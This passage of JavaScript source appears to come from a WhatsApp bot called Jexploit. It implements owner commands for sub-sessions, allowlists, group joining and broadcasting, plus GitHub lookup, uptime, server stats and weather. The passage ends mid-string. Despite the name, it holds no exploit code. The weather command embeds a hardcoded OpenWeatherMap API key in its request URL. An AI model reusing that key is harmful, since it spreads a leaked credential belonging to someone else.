    if (!Access) return reply(mess.owner);
    try {
        const { listSubSessions, getMaxSessions } = require('./lib/subSessions');
        const sessions = listSubSessions();
        const max = getMaxSessions();

        if (sessions.length === 0) {
            reply(`*Sub-sessions:* 0/${max}\n\nNo additional sessions connected. Pair one with ${prefix}pair <SESSION_ID>.`);
        } else {
            const lines = sessions.map((s, i) => {
                const mins = Math.floor((Date.now() - s.connectedAt) / 60000);
                return `${i + 1}. ${s.number} - connected ${mins}m ago`;
            }).join('\n');
            reply(`*Sub-sessions:* ${sessions.length}/${max}\n\n${lines}\n\nRemove one with ${prefix}delsession <number>.`);
        }
    } catch (err) {
        console.error('sessions command error:', err);
        reply(`❌ Error: ${err.message}`);
    }
}
break
case "delsession": {
    if (!Access) return reply(mess.owner);
    if (!text) return reply(`*Usage:* ${prefix}delsession <number>`);

    try {
        const { removeSubSession } = require('./lib/subSessions');
        const result = await removeSubSession(text.trim());

        if (result.ok) {
            reply(`Sub-session has been removed.`);
        } else {
            reply(`❌ ${result.reason || 'Could not remove that sub-session.'}`);
        }
    } catch (err) {
        console.error('delsession command error:', err);
        reply(`❌ Error: ${err.message}`);
    }
}
break
case "allownumber": {
    if (!Access) return reply(mess.owner);
    if (!text) return reply(`*Usage:* ${prefix} allownumber <number>\n\nAdds a number to the sub-session allowlist so it can be paired with ${prefix}pair.`);

    try {
        const { addToAllowlist } = require('./lib/subSessions');
        const result = await addToAllowlist(text.trim());

        if (!result.ok) {
            reply(`❌ ${result.reason}`);
        } else if (result.alreadyPresent) {
            reply(`ℹ️ That number is already on the allowlist.`);
        } else {
            reply(`✅ Added to the sub-session allowlist. You can now run:\n${prefix}pair <SESSION_ID>\n\nfor that number.`);
        }
    } catch (err) {
        console.error('allow command error:', err);
        reply(`❌ Error: ${err.message}`);
    }
}
break
case "unallownumber":
case "disallownumber": {
    if (!Access) return reply(mess.owner);
    if (!text) return reply(`*Usage:* ${prefix}unallow <number>`);

    try {
        const { removeFromAllowlist } = require('./lib/subSessions');
        const result = await removeFromAllowlist(text.trim());

        if (result.ok) {
            reply(`✅ Removed from the sub-session allowlist.`);
        } else {
            reply(`❌ ${result.reason}`);
        }
    } catch (err) {
        console.error('unallow command error:', err);
        reply(`❌ Error: ${err.message}`);
    }
}
break
case "allowednumbers":
case "allowlist": {
    if (!Access) return reply(mess.owner);
    try {
        const { getFullAllowlist } = require('./lib/subSessions');
        const list = await getFullAllowlist();

        if (list.length === 0) {
            reply(`*Sub-session allowlist:* empty\n\nAdd a number with ${prefix}allow <number>.`);
        } else {
            const lines = list.map((n, i) => `${i + 1}. ${n}`).join('\n');
            reply(`*Sub-session allowlist* (${list.length}):\n\n${lines}`);
        }
    } catch (err) {
        console.error('allowed command error:', err);
        reply(`❌ Error: ${err.message}`);
    }
}
break
case "toviewonce": {
if (!Access) return reply(mess.owner);
    if (!quoted) return reply(`*Reply to an Image or Video*`);

    if (/image/.test(mime)) {
      const anuan = await conn.downloadAndSaveMediaMessage(quoted);
      conn.sendMessage(
        m.chat,
        {
          image: { url: anuan },
          caption: mess.done,
          fileLength: "999",
          viewOnce: true
        },
        { quoted: m }
      );
    } else if (/video/.test(mime)) {
      const anuanuan = await conn.downloadAndSaveMediaMessage(quoted);
      conn.sendMessage(
        m.chat,
        {
          video: { url: anuanuan },
          caption: mess.done,
          fileLength: "99999999",
          viewOnce: true
        },
        { quoted: m }
      );
    } else if (/audio/.test(mime)) {
      const bebasap = await conn.downloadAndSaveMediaMessage(quoted);
      conn.sendMessage(m.chat, {
        audio: { url: bebasap },
        mimetype: "audio/mpeg",
        ptt: true,
        viewOnce: true
      });
   }
}
break
case "private": {
if (!Access) return reply(mess.owner) 
conn.public = false
await db.set(botNumber, 'mode', 'private');
reply(`*${global.botname} successfully changed to private mode*.`)
}
break
case "join": {
if (!Access) return reply(mess.owner);
    if (!text) return reply("Enter group link");
    if (!isUrl(args[0]) && !args[0].includes("whatsapp.com")) return reply("Invalid link");

    try {
      const link = args[0].split("https://chat.whatsapp.com/")[1];
      await conn.groupAcceptInvite(link);
      reply("Joined successfully");
    } catch {
      reply("Failed to join group");
    }
}
break
case "broadcast": {
if (!Access) return reply(mess.owner);
    if (args.length === 0) return reply("📢 Please provide a message to broadcast.");
    const message = args.join(' ');
    const groups = Object.keys(await conn.groupFetchAllParticipating());
    for (const groupId of groups) {
        await conn.sendMessage(groupId, { text: message }, { quoted: mek });
    }
    reply("📢 Message broadcasted to all groups.");
}
break
case "groupjids": {
    if (!Access) return reply(mess.owner);
    const groups = await conn.groupFetchAllParticipating();
    const groupJids = Object.keys(groups).join('\n');
    reply(`📝 *Group JIDs:*\n\n${groupJids}`);
}
break
case "request": {
if (!Access) return reply(mess.owner);
    if (!text) return reply(`Example: ${prefix + command} I would like a new feature (specify) to be added.`);

    const requestMsg = `
*REQUEST*

*User*: @${m.sender.split("@")[0]}
*Request*: ${text}

    `;

    const confirmationMsg = `
Hi ${m.pushName},

Your request has been forwarded to my developer.
Please wait for a reply.

*Details:*
${requestMsg}
    `;

    conn.sendMessage("256742932677@s.whatsapp.net", { text: requestMsg, mentions: [m.sender] }, { quoted: m });
    conn.sendMessage(m.chat, { text: confirmationMsg, mentions: [m.sender] }, { quoted: m });
}
break
case "reportbug": {
if (!Access) return reply(mess.owner);
    if (!text) return reply(`Example: ${prefix + command} Hey, play command isn't working`);

    const bugReportMsg = `
*BUG REPORT*

*User*: @${m.sender.split("@")[0]}
*Issue*: ${text}

    `;

    const confirmationMsg = `
Hi ${m.pushName},

Your bug report has been forwarded to my developer.
Please wait for a reply.

*Details:*
${bugReportMsg}
    `;

    conn.sendMessage("256742932677@s.whatsapp.net", { text: bugReportMsg, mentions: [m.sender] }, { quoted: m });
    conn.sendMessage(m.chat, { text: confirmationMsg, mentions: [m.sender] }, { quoted: m });
}
break
case "groupid": {
    if (!Access) return reply(mess.owner);
    if (!q) return reply('*Please provide a group link*!');
    
    let linkRegex = args.join(" ");
    let coded = linkRegex.split("https://chat.whatsapp.com/")[1];
    if (!coded) return reply("Link Invalid");

    conn.query({
      tag: "iq",
      attrs: {
        type: "get",
        xmlns: "w:g2",
        to: "@g.us"
      },
      content: [{ tag: "invite", attrs: { code: coded } }]
    }).then(async (res) => {
      const tee = `${res.content[0].attrs.id ? res.content[0].attrs.id : "undefined"}`;
      reply(tee + '@g.us');
    });
}
break
case 'autotyping':
case 'typing': {
    if (!Access) return reply(mess.owner);
    const autoTyping = await db.get(botNumber, 'autoTyping', false);
    
    if (!Access) return reply(mess.owner);
    
    const mode = args[0]?.toLowerCase();
    if (!mode || !['on', 'off'].includes(mode)) {
        return reply(`❌ Usage: ${prefix}autotyping <on/off>`);
    }
    
    const boolValue = mode === 'on';
    
    // Save to database (batched, efficient!)
    await db.set(botNumber, 'autoTyping', boolValue);
    
    reply(`✅ Auto-typing ${boolValue ? 'enabled' : 'disabled'}`);
    break;
}
case 'autoreact': {
    if (!Access) return reply(mess.owner);
    
    const mode = args[0]?.toLowerCase();
    if (!mode || !['on', 'off'].includes(mode)) {
        const current = await db.get(botNumber, 'autoreact', false);
        return reply(`❌ Usage: ${prefix}autoreact <on/off>\n\nCurrent: ${current ? 'ON ✅' : 'OFF ❌'}`);
    }
    
    const boolValue = mode === 'on';
    await db.set(botNumber, 'autoreact', boolValue);
    reply(`✅ Auto-react ${boolValue ? 'enabled' : 'disabled'}`);
    break;
}
case 'autoread': {
    if (!Access) return reply(mess.owner);
    
    const mode = args[0]?.toLowerCase();
    if (!mode || !['on', 'off'].includes(mode)) {
        const current = await db.get(botNumber, 'autoread', false);
        return reply(`❌ Usage: ${prefix}autoread <on/off>\n\nCurrent: ${current ? 'ON ✅' : 'OFF ❌'}`);
    }
    
    const boolValue = mode === 'on';
    await db.set(botNumber, 'autoread', boolValue);
    reply(`✅ Auto-read ${boolValue ? 'enabled' : 'disabled'}`);
    break;
}
case 'autorecord':
case 'autorecording': {
    if (!Access) return reply(mess.owner);
    
    const mode = args[0]?.toLowerCase();
    if (!mode || !['on', 'off'].includes(mode)) {
        const current = await db.get(botNumber, 'autorecording', false);
        return reply(`❌ Usage: ${prefix}autorecord <on/off>\n\nCurrent: ${current ? 'ON ✅' : 'OFF ❌'}`);
    }
    
    const boolValue = mode === 'on';
    await db.set(botNumber, 'autorecording', boolValue);
    reply(`✅ Auto-recording ${boolValue ? 'enabled' : 'disabled'}`);
    break;
}
case 'antigroupmention':
case 'antigpmention':
case 'agm': {
    if (!Access) return reply(mess.owner);
    if (!m.isAdmin) return reply(global.mess.notadmin);
    if (!m.isBotAdmin) return reply(global.mess.botadmin);
    
    const mode = args[0]?.toLowerCase();
    
    if (!mode || !['on', 'off'].includes(mode)) {
        const current = await db.get(botNumber, 'antigroupmention', false);
        return reply(`❌ *ANTI GROUP MENTION*\n\nCurrent: ${current ? 'ON ✅' : 'OFF ❌'}\n\n📌 *Usage:*\n${prefix}antigroupmention on\n${prefix}antigroupmention off`);
    }
    
    const boolValue = mode === 'on';
    await db.set(botNumber, 'antigroupmention', boolValue);
    
    reply(`✅ Anti Group Mention ${boolValue ? 'enabled' : 'disabled'}`);
    break;
}
case 'aichat':
case 'chatbot':
case 'aichatbot':
case 'setai': {
    if (!Access) return reply(mess.owner);
    
    const mode = args[0]?.toLowerCase();
    const action = args[1]?.toLowerCase();
    
    // Show help menu
    if (!mode || !['on', 'off', 'status', 'text', 'voice', 'both'].includes(mode)) {
        const textStatus = await db.get(botNumber, 'AI_CHAT_TEXT', false);
        const voiceStatus = await db.get(botNumber, 'AI_CHAT_VOICE', false);
        
        return reply(`*🤖 AI CHATBOT SETTINGS*\n\n` +
            `📝 *Text Mode:* ${textStatus ? 'ON ✅' : 'OFF ❌'}\n` +
            `🎙️ *Voice Mode (PTT):* ${voiceStatus ? 'ON ✅' : 'OFF ❌'}\n\n` +
            `*Commands:*\n` +
            `• ${prefix}chatbot text on - Enable text responses\n` +
            `• ${prefix}chatbot text off - Disable text responses\n` +
            `• ${prefix}chatbot voice on - Enable voice responses\n` +
            `• ${prefix}chatbot voice off - Disable voice responses\n` +
            `• ${prefix}chatbot both on - Enable both text & voice\n` +
            `• ${prefix}chatbot both off - Disable both\n` +
            `• ${prefix}chatbot status - Show current settings`);
    }
    
    // Handle status
    if (mode === 'status') {
        const textStatus = await db.get(botNumber, 'AI_CHAT_TEXT', false);
        const voiceStatus = await db.get(botNumber, 'AI_CHAT_VOICE', false);
        return reply(`*🤖 AI CHATBOT STATUS*\n\n` +
            `📝 *Text Mode:* ${textStatus ? 'ON ✅' : 'OFF ❌'}\n` +
            `🎙️ *Voice Mode (PTT):* ${voiceStatus ? 'ON ✅' : 'OFF ❌'}\n\n` +
            `📌 Use ${prefix}chatbot help for more commands`);
    }
    
    // Handle both mode
    if (mode === 'both') {
        if (!action || !['on', 'off'].includes(action)) {
            return reply(`❌ Usage: ${prefix}chatbot both <on/off>\nExample: ${prefix}chatbot both on`);
        }
        
        const boolValue = action === 'on';
        await db.set(botNumber, 'AI_CHAT_TEXT', boolValue);
        await db.set(botNumber, 'AI_CHAT_VOICE', boolValue);
        
        if (boolValue) {
            reply(`✅ AI Chatbot enabled (Text + Voice)\n\nBot will respond with both text and voice messages!`);
        } else {
            reply(`✅ AI Chatbot disabled completely`);
        }
        break;
    }
    
    // Handle text mode
    if (mode === 'text') {
        if (!action || !['on', 'off'].includes(action)) {
            return reply(`❌ Usage: ${prefix}chatbot text <on/off>\nExample: ${prefix}chatbot text on`);
        }
        
        const boolValue = action === 'on';
        await db.set(botNumber, 'AI_CHAT_TEXT', boolValue);
        reply(`✅ Text responses ${boolValue ? 'enabled' : 'disabled'}`);
        break;
    }
    
    // Handle voice mode
    if (mode === 'voice') {
        if (!action || !['on', 'off'].includes(action)) {
            return reply(`❌ Usage: ${prefix}chatbot voice <on/off>\nExample: ${prefix}chatbot voice on`);
        }
        
        const boolValue = action === 'on';
        await db.set(botNumber, 'AI_CHAT_VOICE', boolValue);
        reply(`✅ Voice responses (PTT) ${boolValue ? 'enabled' : 'disabled'}`);
        break;
    }
    
    // Handle on/off (legacy - turns on both)
    if (mode === 'on') {
        await db.set(botNumber, 'AI_CHAT_TEXT', true);
        await db.set(botNumber, 'AI_CHAT_VOICE', true);
        reply(`✅ AI Chatbot enabled (Text + Voice)`);
        break;
    }
    
    if (mode === 'off') {
        await db.set(botNumber, 'AI_CHAT_TEXT', false);
        await db.set(botNumber, 'AI_CHAT_VOICE', false);
        reply(`✅ AI Chatbot disabled`);
        break;
    }
    
    reply(`❌ Invalid command!\n\n📌 Try:\n• ${prefix}chatbot text on\n• ${prefix}chatbot voice on\n• ${prefix}chatbot both on`);
    
}
break
case 'deletepp':
case 'delpp': {
if (!Access) return reply(mess.owner);
conn.removeProfilePicture(conn.user.id)
("*Successfully deleted profile pic*")
}
break 
case "unblockall": {
    if (!Access) return reply(mess.owner);

    try {
      const blockedList = await conn.fetchBlocklist();
      if (!blockedList.length) return reply("✅ No blocked contacts to unblock.");

      for (const user of blockedList) {
        await conn.updateBlockStatus(user, "unblock");
      }

      reply(`✅ Successfully unblocked *${blockedList.length}* contacts.`);
    } catch (error) {
      reply("⚠️ Failed to unblock all contacts.");
    }
}
break
break
case "leave":
case "leavegc": {
if (!m.isGroup) return reply(mess.group);
if (!Access) return reply(mess.owner);
    reply("*Goodbye, it was nice being here!*");
    await sleep(3000);
    await conn.groupLeave(m.chat);
}
break
case "setbio": {
if (!Access) return reply(mess.owner);
if (!text) return reply(`*Text needed*\nExample: ${prefix + command} ${global.botname}`);

    await conn.updateProfileStatus(text);
    reply(`*Successfully updated bio to "${text}"*`);
}
break
case "p":
case "ping": {
const startTime = performance.now();

    try {
      const sentMessage = await conn.sendMessage(m.chat, {
        text: "🔸Pong!",
        contextInfo: { quotedMessage: m.message }
      });
      
      const endTime = performance.now();
      const latency = `${(endTime - startTime).toFixed(2)} ms`;
      
      await conn.sendMessage(m.chat, {
        text: `*🏓 ${global.botname} Speed:* ${latency}`,
        edit: sentMessage.key, 
        contextInfo: { quotedMessage: m.message }
      });

    } catch (error) {
      console.error('Error sending ping message:', error);
      await conn.sendMessage(m.chat, {
        text: 'An error occurred while trying to ping.',
        contextInfo: { quotedMessage: m.message }
      });
   }
}
break
case "up":
case "uptime": {
    const startTime = performance.now();

    try {
        const sentMessage = await conn.sendMessage(m.chat, {
            text: "⚡ Testing connection...",
            contextInfo: { quotedMessage: m.message }
        });
        
        const endTime = performance.now();
        const ping = `${(endTime - startTime).toFixed(2)}`;
        
        // Get SERVER uptime
        const serverUptime = getServerUptime();
        
        const botInfo = `🔸 *Uptime* : *${serverUptime}*`;
        
        await conn.sendMessage(m.chat, {
            text: botInfo,
            edit: sentMessage.key,
            contextInfo: { quotedMessage: m.message }
        });

    } catch (error) {
        console.error('❌ Uptime error:', error);
        await conn.sendMessage(m.chat, {
            text: `❌ Error: ${error.message}`,
            contextInfo: { quotedMessage: m.message }
        });
    }
}
break
case "script":
case "sc": {
   try {
            const repoOwner = "Kevintech-hub";
            const repoName = "Jexploit-Bot";
            const apiUrl = `https://api.github.com/repos/${repoOwner}/${repoName}`;
            
            const { data } = await axios.get(apiUrl, {
                timeout: 5000,
                headers: { 'User-Agent': 'Vesper-Xmd Bot' }
            });

            const repoInfo = `
╭──❖ 「 *Jexploit Repository*」 ❖──
│
🔸 *Repository*  : ${data.name || repoName}
🔸 *Owner*       : ${repoOwner}
🔸 *Description* : ${data.description || 'No description'}
│
🔹 *Stars*       :  ${data.stargazers_count || 0}
🔹 *Forks*       :  ${data.forks_count || 0}
🔹 *Issues*      :  ${data.open_issues_count || 0}
🔹 *Watchers*    : 👀 ${data.watchers_count || 0}
│
🔸 *Language*    : ${data.language || 'N/A'}
🔸 *License*     : ${data.license?.name || 'None'}
🔸 *Created*     : ${new Date(data.created_at).toLocaleDateString()}
🔸 *Updated*     :  ${new Date(data.updated_at).toLocaleDateString()}
│
🔹 *GitHub Link* :
🔹 https://github.com/${repoOwner}/${repoName}
│
╰─────────────────❖

✨ @${m.sender.split("@")[0]} *Don't forget to ⭐ star the repo!* ✨`;

            const thumbnailUrl = 'https://i.ibb.co/rR9TKcBH/f05860da845e.jpg';
            
            await conn.sendMessage(m.chat, {
                text: repoInfo,
                contextInfo: {
                    mentionedJid: [m.sender],
                    externalAdReply: {
                        title: "🌟 JEXPLOIT REPOSITORY",
                        body: `⭐ ${data.stargazers_count || 0} Stars | 🍴 ${data.forks_count || 0} Forks`,
                        thumbnailUrl: thumbnailUrl,  
                        sourceUrl: `https://github.com/${repoOwner}/${repoName}`,
                        mediaType: 1,
                        renderLargerThumbnail: true
                    }
                }
            }, { quoted: m });

        } catch (error) {
            console.error('Repo error:', error);
            const fallbackInfo = `
╭──❖ 「 REPOSITORY 」 ❖──
│
🔸 *Repository* : Jexploit-Bot
🔸 *Owner*      : Kevintech-hub
🔸 *GitHub*     : https://github.com/Kevintech-hub/Jexploit-Bot
│
╰─────────────────❖

✨ @${m.sender.split("@")[0]} *Visit the repo to ⭐ star!* ✨`;

            await conn.sendMessage(m.chat, { 
                text: fallbackInfo,
                contextInfo: { 
                    mentionedJid: [m.sender],
                    externalAdReply: {
                        title: `${global.botname}`,
                        body: "GitHub Repository",
                        thumbnailUrl: 'https://i.ibb.co/rR9TKcBH/f05860da845e.jpg',
                        sourceUrl: "https://github.com/Kevintech-hub/Vesper-Xmd"
                    }
                }
            }, { quoted: m });
        }
}
break
case 'github':
case 'repo': {
    try {
        const githubCommand = require('./KelvinCmds/github');

        await githubCommand(conn, m.chat, m, buttonHandler);
    } catch (error) {
        console.error('Error in github command:', error);
        reply('❌ Error fetching repository information.');
    }
    
}
break
case "githubsearch": {
    if (!text) {
        return reply(`*🔍 GITHUB SEARCH*\n\nUsage: ${prefix}githubsearch <query>\nExample: ${prefix}githubsearch Kevintech-hub`);
    }

    await reply(`🔍 Searching GitHub for: ${text}...`);
    await conn.sendMessage(m.chat, { react: { text: "🔍", key: m.key } });

    try {
        const apiUrl = `https://api.nexray.eu.cc/search/github?q=${encodeURIComponent(text)}`;
        const response = await axios.get(apiUrl, { timeout: 15000 });
        const data = response.data;

        if (!data.status || !data.result || data.result.length === 0) {
            return reply(`❌ No results found for: "${text}"`);
        }

        const results = data.result.slice(0, 10);
        let message = `🔍 *GITHUB SEARCH RESULTS*\n📌 Query: ${text}\n📊 Found: ${data.result.length} results\n\n`;

        for (let i = 0; i < results.length; i++) {
            const item = results[i];
            const repo = item.repository;
            const file = item.file;
            const author = item.author;
            
            message += `*${i + 1}. ${file.name}*\n`;
            message += `📦 Repo: ${repo.full_name}\n`;
            message += `📝 Desc: ${repo.description || 'No description'}\n`;
            message += `⭐ Stars: ${repo.stars} | 🍴 Forks: ${repo.forks}\n`;
            message += `💻 Language: ${repo.language || 'N/A'}\n`;
            message += `👤 Author: ${author.name}\n`;
            message += `🔗 URL: ${repo.url}\n`;
            message += `📄 Raw: ${file.raw_url}\n\n`;
        }

        if (data.result.length > 10) {
            message += `_...and ${data.result.length - 10} more results_\n`;
        }

        await conn.sendMessage(m.chat, { text: message }, { quoted: m });
        await conn.sendMessage(m.chat, { react: { text: "✅", key: m.key } });

    } catch (error) {
        console.error('GitHub search error:', error);
        await conn.sendMessage(m.chat, { react: { text: "❌", key: m.key } });
        reply(`❌ Failed to search GitHub: ${error.message}`);
    }
    
}
break
case 'searchrepo':
case 'findrepo':
case 'reposearch': {
    if (!text) {
        return reply(`*🔍 GITHUB REPO SEARCH*\n\n*Usage:* ${prefix}${command} <owner>/<repo>\n*Example:* ${prefix}${command} Kevintech-hub/Jexploit-Bot`);
    }

    // Parse owner/repo from user input
    let owner, repo;

    if (text.includes('/')) {
        const parts = text.split('/').map(s => s.trim()).filter(Boolean);
        owner = parts[0];
        repo = parts[1];
    } else if (text.includes('github.com')) {
        // Handle full URL: https://github.com/owner/repo
        const match = text.match(/github\.com\/([^\/\s]+)\/([^\/\s]+)/i);
        if (match) {
            owner = match[1];
            repo = match[2].replace(/\.git$/, '');
        }
    }

    if (!owner || !repo) {
        return reply(`❌ *Invalid format!*\n\nPlease provide the repo as *owner/repo*.\n*Example:* ${prefix}${command} Kevintech-hub/Jexploit-Bot`);
    }

    await conn.sendMessage(m.chat, { react: { text: '🔍', key: m.key } });

    try {
        const apiUrl = `${global.wow}info/github-repo?owner=${encodeURIComponent(owner)}&repo=${encodeURIComponent(repo)}&apikey=${global.KevinApi}`;

        const response = await axios.get(apiUrl, { timeout: 15000 });
        const data = response.data;

        if (!data?.status || !data?.data) {
            await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
            return reply(`❌ *Repo not found:* ${owner}/${repo}\n\nDouble-check the spelling or make sure the repo is public.`);
        }

        const r = data.data;

        const formatNumber = (n) => {
            if (n === undefined || n === null) return '0';
            if (n >= 1000000) return (n / 1000000).toFixed(1) + 'M';
            if (n >= 1000) return (n / 1000).toFixed(1) + 'K';
            return String(n);
        };

        const formatDate = (iso) => {
            try {
                return new Date(iso).toLocaleDateString('en-US', {
                    year: 'numeric', month: 'short', day: 'numeric'
                });
            } catch (_) {
                return 'N/A';
            }
        };

        const repoCard =
`╭──❖ 「 *GITHUB REPO* 」 ❖──
│
│ 📦 *Name:* ${r.full_name || `${owner}/${repo}`}
│ 📝 *Description:* ${r.description || '_No description_'}
│ 🔤 *Language:* ${r.language || 'N/A'}
│ 🔒 *Visibility:* ${r.private ? 'Private' : 'Public'}${r.fork ? ' (Fork)' : ''}
│
│ ⭐ *Stars:* ${formatNumber(r.stars)}
│ 👁️ *Watchers:* ${formatNumber(r.watchers)}
│ 🍴 *Forks:* ${formatNumber(r.forks)}
│ 🐛 *Open Issues:* ${formatNumber(r.open_issues)}
│ 📦 *Size:* ${r.size_kb ? formatNumber(r.size_kb) + ' KB' : 'N/A'}
│
│ 🌿 *Default Branch:* ${r.default_branch || 'main'}
│ 📜 *License:* ${r.license || 'None'}
│ 📅 *Created:* ${formatDate(r.created_at)}
│ 🔄 *Updated:* ${formatDate(r.updated_at)}
│ 🚀 *Last Push:* ${formatDate(r.pushed_at)}
│
│ 👤 *Owner:* ${r.owner?.login || owner}
│ 🔗 *Repo:* ${r.html_url || `https://github.com/${owner}/${repo}`}
│
╰─────────────────❖

✨ @${m.sender.split('@')[0]} *Use the link above to check it out!* ✨`;

        // Pick a thumbnail: owner's avatar looks nice
        const thumbnailUrl = r.owner?.avatar_url || 'https://github.githubassets.com/images/modules/logos_page/GitHub-Mark.png';

        await conn.sendMessage(m.chat, {
            text: repoCard,
            contextInfo: {
                mentionedJid: [m.sender],
                externalAdReply: {
                    title: `🔍 ${r.full_name || `${owner}/${repo}`}`,
                    body: `⭐ ${formatNumber(r.stars)}  •  🍴 ${formatNumber(r.forks)}  •  👁️ ${formatNumber(r.watchers)}`,
                    thumbnailUrl: thumbnailUrl,
                    sourceUrl: r.html_url || `https://github.com/${owner}/${repo}`,
                    mediaType: 1,
                    renderLargerThumbnail: true
                }
            }
        }, { quoted: m });

        await conn.sendMessage(m.chat, { react: { text: '✅', key: m.key } });

    } catch (error) {
        console.error('[SEARCHREPO] Error:', error.message);
        await conn.sendMessage(m.chat, { react: { text: '❌', key: m.key } });
        reply(`❌ *Failed to fetch repo info.*\n\n${error.message}`);
    }
}
break
case "alive": {
    const serverUptime = getServerUptime();
    
    const videoUrls = [
        'https://files.catbox.moe/wcicss.mp4',
        'https://files.catbox.moe/ti22nx.mp4',
        'https://files.catbox.moe/twhca6.mp4'
    ];
    
    const randomVideoUrl = videoUrls[Math.floor(Math.random() * videoUrls.length)];
    
    await conn.sendMessage(
        m.chat, 
        { 
            video: { url: randomVideoUrl },
            mimetype: 'video/mp4',
            fileName: 'Jexploit-Alive.mp4',
            caption: `*🌹Hi. I am 👑 ${global.botname}, a friendly WhatsApp bot from Uganda 🇺🇬, created by Kevin tech. Don't worry, I'm still Alive☺🚀*\n\n*⏰ Uptime: ${serverUptime}*`
        },
        { quoted: m }
    ).catch(err => {
        console.error('Video failed:', err.message);
        return conn.sendMessage(m.chat, {
            text: `*🌹Hi. I am 👑 Jexploit, a friendly WhatsApp bot from Uganda 🇺🇬, created by Kevin tech. Don't worry, I'm still Alive☺🚀*\n\n*⏰ Uptime:${serverUptime}*`
        }, { quoted: m });
    });
    
    break;
}

case 'botinfo': {
    const botInfo = `
╭─ ⌬ Bot Info
│ • Name     : ${global.botname}
│ • Owner    : ${global.ownername}
│ • Version  : ${global.versions}
│ • ᴄᴍᴅs    : 100+
│ • Developer: Kelvin tech
│ • Runtime  : ${runtime(require('./lib/uptime').seconds())}
╰─────────────`;

    const videoUrls = [
        'https://files.catbox.moe/wcicss.mp4',
        'https://files.catbox.moe/ti22nx.mp4',
        'https://files.catbox.moe/twhca6.mp4'
    ];
    
    const randomVideoUrl = videoUrls[Math.floor(Math.random() * videoUrls.length)];
    
    await conn.sendMessage(
        m.chat, 
        { 
            video: { url: randomVideoUrl },
            mimetype: 'video/mp4',
            fileName: 'Jexploit-Info.mp4',
            caption: `*🌹Hi. I am 👑 ${global.botname}, a friendly WhatsApp bot.*${botInfo}`
        },
        { quoted: m }
    ).catch(err => {
        console.error('Video failed:', err.message);
        return conn.sendMessage(m.chat, {
            text: `*🌹Hi. I am 👑 Jexploit, a friendly WhatsApp bot.*${botInfo}`
        }, { quoted: m });
    });

    
}
break
case "bothosting": {
try {
        

        const message = `
*STEPS ON HOW TO DEPLOY A WHATSAPP BOT*
First you need a GitHub account.
Create one using the link:
https://github.com/

Secondly create a discord account.
https://discord.com/login

Once your done creating and verifying the two account, move over to the next step.

*NEXT STEPS*
Next step is to fork the bot repository. Click the link
https://github.com/Kevintech-hub/Jexploit-Bot

Then download the zip file.

Now authorise your discord account then claim coins for 3days, each day u can claim 10 coins.


https://bot-hosting.net/?aff=1454800083857051814

*NOTE:* Some bot require larger server to process while. (25 coin)

When your done creating a server (25 coin) open the server.

Upload your bot code you have downloaded

Start server Enjoy 😉
        `.trim();

        await conn.sendMessage(from, {
            image: { url: 'https://files.catbox.moe/9sazwf.jpg' },
            caption: message,
            contextInfo: {
                mentionedJid: [m.sender],
                forwardingScore: 999,
                isForwarded: true,
                forwardedNewsletterMessageInfo: {
                    newsletterJid: '120363401548261516@newsletter',
                    newsletterName: '🪀『JEXPLOIT』🪀',
                    serverMessageId: 143
                }
            }
        }, { quoted: mek });

    } catch (e) {
        console.error("Support Cmd Error:", e);
        reply(`⚠️ An error occurred:\n${e.message}`);
    }
}
break
case "serverinfo":
case "stats":
case "botstats": {
    const start = performance.now();
    const cpus = os.cpus();
    const uptimeSeconds = os.uptime();
    const muptime = runtime(require('./lib/uptime').seconds()).trim();
    const uptimeDays = Math.floor(uptimeSeconds / 86400);
    const uptimeHours = Math.floor((uptimeSeconds % 86400) / 3600);
    const uptimeMinutes = Math.floor((uptimeSeconds % 3600) / 60);
    const totalMem = os.totalmem();
    const freeMem = os.freemem();
    const usedMem = totalMem - freeMem;
    const formattedUsedMem = formatSize(usedMem);
    const formattedTotalMem = formatSize(totalMem);
    const loadAverage = os.loadavg().map(avg => avg.toFixed(2)).join(", ");
    const speed = (performance.now() - start).toFixed(3);
    
    const memPercent = ((usedMem / totalMem) * 100).toFixed(1);
    
    let totalIdle = 0, totalTick = 0;
    const cpusInfo = cpus.map(cpu => {
        let total = 0;
        for (let type in cpu.times) {
            total += cpu.times[type];
        }
        const idle = cpu.times.idle;
        const usage = ((total - idle) / total) * 100;
        totalIdle += idle;
        totalTick += total;
        return usage;
    });
    const avgCpuUsage = (cpusInfo.reduce((a, b) => a + b, 0) / cpusInfo.length).toFixed(1);
    
    const ramBarLength = 15;
    const ramFilled = Math.round((usedMem / totalMem) * ramBarLength);
    const ramBar = '█'.repeat(ramFilled) + '░'.repeat(ramBarLength - ramFilled);
    
    const cpuFilled = Math.round(avgCpuUsage / 6.7);
    const cpuBar = '█'.repeat(Math.min(cpuFilled, ramBarLength)) + '░'.repeat(Math.max(0, ramBarLength - cpuFilled));
    
    const serverInfo = `🔹 SERVER STATISTICS 🔹
    
🔸 SYSTEM
   CPU    : ${cpus[0].model.split('@')[0].trim()}
   Cores  : ${cpus.length}
   OS     : ${os.platform()} (${os.arch()})
   
🔸 PERFORMANCE
   CPU    : ${avgCpuUsage}% ${cpuBar}
   RAM    : ${memPercent}% ${ramBar}
   Used   : ${formattedUsedMem} / ${formattedTotalMem}
   Load   : ${loadAverage}
   
🔸 UPTIME
   System : ${uptimeDays}d ${uptimeHours}h ${uptimeMinutes}m
   Bot    : ${muptime}
   Ping   : ${speed}ms
   
🔸 HOST
   Name   : ${detectPlatform()}
   
🔹 ${global.wm || 'Vesper-Xmd'} 🔹`;

    await reply(serverInfo);
    
}
break
case 'weather': {
                      try {

if (!text) return reply("provide a city/town name");

const response = await fetch(`http://api.openweathermap.org/data/2.5/weather?q=${text}&units=metric&appid=1ad47ec6172f19dfaf89eb3307f74785`);
        const data = await response.json();

console.log("Weather data:",data);

        const cityName = data.name;
        const temperature = data.main.temp;
        const feelsLike = data.main.feels_like;
        const minTemperature = data.main.temp_min;
        const maxTemperature = data.main.temp_max;
        const description = data.weather[0].description;
        const humidity = data.main.humidity;
        const windSpeed = data.wind.speed;
        const rainVolume = data.rain ? data.rain['1h'] : 0;
        const cloudiness = data.clouds.all;
        const sunrise = new Date(data.sys.sunrise * 1000);
        const sunset = new Date(data.sys.sunset * 1000);

await m.reply(`❄️ Weather in ${cityName}

🌡️ Temperature: ${temperature}°C
📝 Description: ${description}
❄️ Humidity: ${humidity}%
🌀 Wind Speed: ${windSpeed} m/s
🌧️ Rain Volume (last hour): ${rainVolume} mm
☁️ Cloudiness: ${cloudiness}%
🌄 Sunrise: ${sunrise.toLocaleTimeString()}
